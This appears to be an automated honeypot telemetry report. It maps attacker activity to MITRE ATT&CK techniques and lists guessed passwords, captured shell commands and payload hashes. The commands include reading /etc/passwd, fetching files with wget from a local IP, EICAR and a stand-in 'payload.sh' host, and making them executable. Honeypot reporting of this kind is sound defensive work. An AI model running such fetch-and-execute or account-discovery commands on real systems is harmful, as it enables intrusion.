# Honeypot Threat Intelligence & Telemetry Summary
**Generated:** 2026-11-24 10:45 UTC

## 1. Observed MITRE ATT&CK Techniques
- **T1059.004 - Command and Scripting Interpreter: Unix Shell**: 7 events
- **T1110.001 - Brute Force: Password Guessing**: 5 events
- **T1105 - Ingress Tool Transfer**: 5 events
- **T1082 - System Information Discovery**: 2 events
- **T1033 - System Owner/User Discovery**: 2 events
- **T1087.001 - Account Discovery: Local Account**: 2 events

## 2. Captured Credentials (`username:password`)
- `admin:ChangeMe123` (2 attempts)
- `root:AdminPass@123` (1 attempts)
- `admin:Password123` (1 attempts)
- `ftpadmin:Winter2026!` (1 attempts)

## 3. Executed Shell Commands
- `uname -a` — mapped to **T1082 (System Information Discovery)**
- `id` — mapped to **T1033 (System Owner/User Discovery)**
- `cat /etc/passwd` — mapped to **T1087.001 (Account Discovery: Local Account)**
- `wget http://172.18.0.1:8888/eicar.com` — mapped to **T1105 (Ingress Tool Transfer)**
- `chmod +x eicar.com` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `exit` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `elnet 127.0.0.1 23` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `wget https://secure.eicar.org/eicar.com` — mapped to **T1105 (Ingress Tool Transfer)**
- `exitexit` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `exit` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `uname -a` — mapped to **T1082 (System Information Discovery)**
- `whoami` — mapped to **T1033 (System Owner/User Discovery)**
- `cat /etc/passwd` — mapped to **T1087.001 (Account Discovery: Local Account)**
- `wget http://example.com/payload.sh` — mapped to **T1105 (Ingress Tool Transfer)**
- `exitexit` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**
- `exit` — mapped to **T1059.004 (Command and Scripting Interpreter: Unix Shell)**

## 4. Captured Payload Hashes (SHA-256)
- `275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f` (Source URL: `https://secure.eicar.org/eicar.com`)
- `25ddf2c883e0d1958ea971d279a7e4f0fd446724ee3db7db19dadabd4a62e484` (Source URL: `http://example.com/payload.sh`)
